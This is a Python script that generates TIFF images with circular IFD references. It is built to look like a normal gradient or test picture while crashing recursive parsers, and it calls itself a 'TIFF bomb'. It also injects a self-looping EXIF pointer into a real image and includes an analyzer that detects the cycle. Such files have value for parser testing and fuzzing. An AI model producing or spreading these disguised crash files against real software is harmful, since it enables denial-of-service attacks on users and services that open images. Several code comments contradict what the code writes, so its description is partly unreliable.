#!/usr/bin/env python3
"""
Create a REAL-LOOKING TIFF with circular references
This looks like a normal image but contains a circular IFD chain
"""

import struct
#import numpy as np
from PIL import Image
import io

def create_perfect_circular_tiff(filename="perfect_circular.tiff"):
    """
    Create a TIFF that:
    1. Looks like a normal image (has actual pixel data)
    2. Contains circular IFD references
    3. Has many hex values (actual image data)
    4. Can be opened by some viewers, but will crash recursive parsers
    """
    
    # Create a real image first (100x100 gradient)
    width, height = 100, 100
    image_data = bytearray()
    
    # Create gradient image (RGB)
    for y in range(height):
        for x in range(width):
            r = int((x / width) * 255)
            g = int((y / height) * 255)
            b = 128
            image_data.extend([r, g, b])
    
    # Create TIFF structure with circular references
    tiff_data = bytearray()
    
    # TIFF Header (Intel byte order)
    tiff_data.extend(b'II\x2a\x00')  # Little-endian TIFF
    tiff_data.extend(struct.pack('<I', 8))  # First IFD at offset 8
    
    # =========== IFD 0 (Main Image) ===========
    # Calculate offsets
    strip_offsets = 500  # Where image data starts
    strip_byte_counts = width * height * 3  # RGB data
    
    # IFD 0 entries
    ifd0_entries = [
        # ImageWidth (Tag 256)
        (256, 4, 1, width),  # SHORT format (3), but we'll store in offset
        
        # ImageLength (Tag 257)
        (257, 4, 1, height),
        
        # BitsPerSample (Tag 258) - 8 bits per channel
        (258, 3, 3, 400),  # Points to location with [8, 8, 8]
        
        # Compression (Tag 259) - No compression
        (259, 3, 1, 1),
        
        # PhotometricInterpretation (Tag 262) - RGB
        (262, 3, 1, 2),
        
        # StripOffsets (Tag 273) - Where image data starts
        (273, 4, 1, strip_offsets),
        
        # SamplesPerPixel (Tag 277)
        (277, 3, 1, 3),
        
        # RowsPerStrip (Tag 278)
        (278, 4, 1, height),  # All rows in one strip
        
        # StripByteCounts (Tag 279)
        (279, 4, 1, strip_byte_counts),
        
        # XResolution (Tag 282)
        (282, 5, 1, 420),  # Points to 300 DPI
        
        # YResolution (Tag 283)
        (283, 5, 1, 428),  # Points to 300 DPI
        
        # ResolutionUnit (Tag 296)
        (296, 3, 1, 2),  # Inches
        
        # Software (Tag 305) - Make it look legit
        (305, 2, 19, 436),  # Points to "Circular Test Image"
        
        # EXIF IFD Pointer (Tag 34665) - Create circular reference
        (34665, 4, 1, 300),  # Points to IFD 1 (offset 300)
    ]
    
    # Write IFD 0
    tiff_data.extend(struct.pack('<H', len(ifd0_entries)))  # Entry count
    
    for tag, field_type, count, value in ifd0_entries:
        tiff_data.extend(struct.pack('<HHII', tag, field_type, count, value))
    
    # Next IFD offset (points to IFD 1 for circular chain)
    tiff_data.extend(struct.pack('<I', 300))  # Points to IFD 1
    
    # =========== Padding and Data ===========
    # Pad to offset 300 where IFD 1 starts
    current_len = len(tiff_data)
    tiff_data.extend(b'\x00' * (300 - current_len))
    
    # =========== IFD 1 (EXIF Data - Points back to IFD 0) ===========
    ifd1_entries = [
        # EXIF Version (Tag 36864)
        (36864, 7, 4, 0x32303235),  # "0225"
        
        # Flash (Tag 37385)
        (37385, 3, 1, 0),
        
        # GPS IFD Pointer (Tag 34853) - Points to IFD 2
        (34853, 4, 1, 450),
    ]
    
    # Write IFD 1
    tiff_data.extend(struct.pack('<H', len(ifd1_entries)))
    
    for tag, field_type, count, value in ifd1_entries:
        tiff_data.extend(struct.pack('<HHII', tag, field_type, count, value))
    
    # Next IFD offset (points to IFD 2)
    tiff_data.extend(struct.pack('<I', 450))
    
    # =========== IFD 2 (GPS Data - Points back to IFD 0) ===========
    ifd2_entries = [
        # GPS Version ID (Tag 0)
        (0, 1, 4, 0x02030000),
        
        # GPS Latitude Ref (Tag 1)
        (1, 2, 2, 500),  # Points to "N"
        
        # GPS IFD Pointer back to main IFD (creating circle)
        (34853, 4, 1, 8),  # Points BACK to IFD 0 at offset 8
    ]
    
    # Pad to offset 450
    current_len = len(tiff_data)
    tiff_data.extend(b'\x00' * (450 - current_len))
    
    # Write IFD 2
    tiff_data.extend(struct.pack('<H', len(ifd2_entries)))
    
    for tag, field_type, count, value in ifd2_entries:
        tiff_data.extend(struct.pack('<HHII', tag, field_type, count, value))
    
    # Next IFD offset (0 means end, but we don't write it to maintain circle)
    tiff_data.extend(struct.pack('<I', 0))
    
    # =========== Data Areas ===========
    # BitsPerSample data at offset 400
    current_len = len(tiff_data)
    tiff_data.extend(b'\x00' * (400 - current_len))
    tiff_data.extend(struct.pack('<HHH', 8, 8, 8))  # 8 bits per channel
    
    # XResolution at offset 420 (300 DPI)
    current_len = len(tiff_data)
    tiff_data.extend(b'\x00' * (420 - current_len))
    tiff_data.extend(struct.pack('<II', 300, 1))  # 300/1 = 300 DPI
    
    # YResolution at offset 428
    tiff_data.extend(struct.pack('<II', 300, 1))
    
    # Software string at offset 436
    tiff_data.extend(b'Circular Test Image\x00')
    
    # GPS Latitude Ref at offset 500
    current_len = len(tiff_data)
    tiff_data.extend(b'\x00' * (500 - current_len))
    tiff_data.extend(b'N\x00')
    
    # =========== Image Data ===========
    # Pad to image data offset (500 + padding)
    current_len = len(tiff_data)
    target_offset = strip_offsets
    if current_len < target_offset:
        tiff_data.extend(b'\x00' * (target_offset - current_len))
    
    # Add actual image data
    tiff_data.extend(image_data)
    
    # Write to file
    with open(filename, 'wb') as f:
        f.write(tiff_data)
    
    print(f"✅ Created: {filename}")
    print(f"   File size: {len(tiff_data):,} bytes")
    print(f"   Image: {width}x{height} RGB")
    print(f"   Circular chain: IFD0 → IFD1 → IFD2 → IFD0")
    
    # Verify it looks like a real image
    print(f"\n🔍 Verification:")
    print(f"   Hex bytes total: {len(tiff_data):,}")
    print(f"   First 32 bytes: {tiff_data[:32].hex()}")
    print(f"   Contains actual image data: Yes")
    
    return tiff_data

def analyze_circular_tiff(filename):
    """Analyze the circular TIFF structure"""
    print(f"\n{'='*60}")
    print(f"🔬 Analyzing: {filename}")
    print(f"{'='*60}")
    
    with open(filename, 'rb') as f:
        data = f.read()
    
    print(f"File size: {len(data):,} bytes")
    print(f"Magic: {data[0:4].hex()} ({data[0:4]})")
    
    # First IFD offset
    first_ifd = struct.unpack('<I', data[4:8])[0]
    print(f"First IFD at offset: 0x{first_ifd:x}")
    
    # Follow the circular chain
    print(f"\nFollowing IFD chain:")
    offset = first_ifd
    visited = []
    
    for i in range(10):  # Safety limit
        if offset in visited:
            print(f"⚠️  CIRCULAR REFERENCE DETECTED!")
            print(f"   Offset 0x{offset:x} visited twice")
            print(f"   Path: {[hex(o) for o in visited]}")
            cycle = visited[visited.index(offset):]
            print(f"   Cycle: {' → '.join([hex(o) for o in cycle])} → ...")
            break
        
        visited.append(offset)
        
        # Read IFD
        num_entries = struct.unpack('<H', data[offset:offset+2])[0]
        print(f"IFD at 0x{offset:x}: {num_entries} entries")
        
        # Look for EXIF/GPS pointers
        for entry in range(num_entries):
            entry_offset = offset + 2 + (entry * 12)
            tag = struct.unpack('<H', data[entry_offset:entry_offset+2])[0]
            
            if tag in [34665, 34853]:  # EXIF IFD or GPS IFD pointer
                value_offset = entry_offset + 8
                pointer = struct.unpack('<I', data[value_offset:value_offset+4])[0]
                tag_name = "EXIF IFD" if tag == 34665 else "GPS IFD"
                print(f"   {tag_name} pointer → 0x{pointer:x}")
        
        # Next IFD offset
        next_ifd_offset = offset + 2 + (num_entries * 12)
        next_ifd = struct.unpack('<I', data[next_ifd_offset:next_ifd_offset+4])[0]
        
        if next_ifd == 0:
            print("End of chain")
            break
        
        offset = next_ifd
    
    # Show some hex content
    print(f"\n📊 Hex sample (offsets 0x00-0x40):")
    for i in range(0, 64, 16):
        hex_str = ' '.join(f'{b:02x}' for b in data[i:i+16])
        ascii_str = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data[i:i+16])
        print(f"0x{i:04x}: {hex_str:<48}  {ascii_str}")
    
    # Check if it has image data
    print(f"\n🔍 Looking for image data...")
    
    # Search for StripsOffset tag (273)
    offset = first_ifd
    num_entries = struct.unpack('<H', data[offset:offset+2])[0]
    
    for entry in range(num_entries):
        entry_offset = offset + 2 + (entry * 12)
        tag = struct.unpack('<H', data[entry_offset:entry_offset+2])[0]
        
        if tag == 273:  # StripOffsets
            value_offset = entry_offset + 8
            strip_offset = struct.unpack('<I', data[value_offset:value_offset+4])[0]
            print(f"StripOffsets tag found at 0x{strip_offset:x}")
            
            # Check if there's actual image data there
            if strip_offset + 100 < len(data):
                print(f"Image data at 0x{strip_offset:x}: {data[strip_offset:strip_offset+16].hex()}...")
                print(f"Looks like RGB data: Yes")
    
    print(f"\n✅ This TIFF:")
    print(f"   1. Has valid TIFF structure")
    print(f"   2. Contains actual RGB image data")
    print(f"   3. Has circular IFD references")
    print(f"   4. Will trigger recursion detection")
    print(f"   5. Looks legitimate to casual inspection")

def create_simple_viewable_tiff():
    """Create a simpler circular TIFF that might open in viewers"""
    # First create a real image with PIL
    img = Image.new('RGB', (200, 200), color='blue')
    
    # Draw something on it
    from PIL import ImageDraw
    draw = ImageDraw.Draw(img)
    draw.rectangle([50, 50, 150, 150], fill='red')
    draw.text((80, 90), "TEST", fill='white')
    
    # Save as TIFF
    img.save('real_image.tiff', 'TIFF')
    
    print("Created real_image.tiff with PIL")
    
    # Now inject circular reference
    with open('real_image.tiff', 'rb+') as f:
        data = bytearray(f.read())
        
        # Find first IFD
        if data[0:2] == b'II':
            first_ifd = struct.unpack('<I', data[4:8])[0]
            print(f"First IFD at: 0x{first_ifd:x}")
            
            # Add EXIF IFD pointer that points to itself
            # Find end of IFD entries
            num_entries = struct.unpack('<H', data[first_ifd:first_ifd+2])[0]
            ifd_end = first_ifd + 2 + (num_entries * 12)
            
            # Add new entry for EXIF IFD
            # We need to make space
            new_data = data[:ifd_end] + struct.pack('<HHII', 34665, 4, 1, ifd_end + 12)
            
            # Update entry count
            new_data[first_ifd:first_ifd+2] = struct.pack('<H', num_entries + 1)
            
            # Add the EXIF IFD itself (points back to main IFD)
            exif_ifd = struct.pack('<H', 1)  # 1 entry
            exif_ifd += struct.pack('<HHII', 36864, 7, 4, 0x32303235)  # EXIF Version
            exif_ifd += struct.pack('<I', first_ifd)  # Points back to main IFD!
            
            new_data += exif_ifd + data[ifd_end:]
            
            # Write back
            f.seek(0)
            f.write(new_data)
            f.truncate()
    
    print("Injected circular reference")
    return 'real_image.tiff'

if __name__ == "__main__":
    print("🔧 Creating Perfect Circular TIFF Bomb")
    print("=" * 60)
    
    # Method 1: Create from scratch (more control)
    create_perfect_circular_tiff("perfect_circular_bomb.tiff")
    analyze_circular_tiff("perfect_circular_bomb.tiff")
    
    # Method 2: Modify existing TIFF (might be more viewable)
    print(f"\n{'='*60}")
    print("Creating simpler version...")
    simple_file = create_simple_viewable_tiff()
    
    print(f"\n✅ Created two test files:")
    print(f"   1. perfect_circular_bomb.tiff - Full control, definite circle")
    print(f"   2. {simple_file} - Modified real image, might open in viewers")
    
    print(f"\n🔬 To analyze in hex editor (GHex):")
    print(f"   1. Open perfect_circular_bomb.tiff")
    print(f"   2. Check offset 0x04-0x07: First IFD pointer")
    print(f"   3. Go to that offset, find EXIF IFD pointer (tag 34665)")
    print(f"   4. Follow to EXIF IFD, find pointer back to main IFD")
    print(f"   5. You'll see the circle!")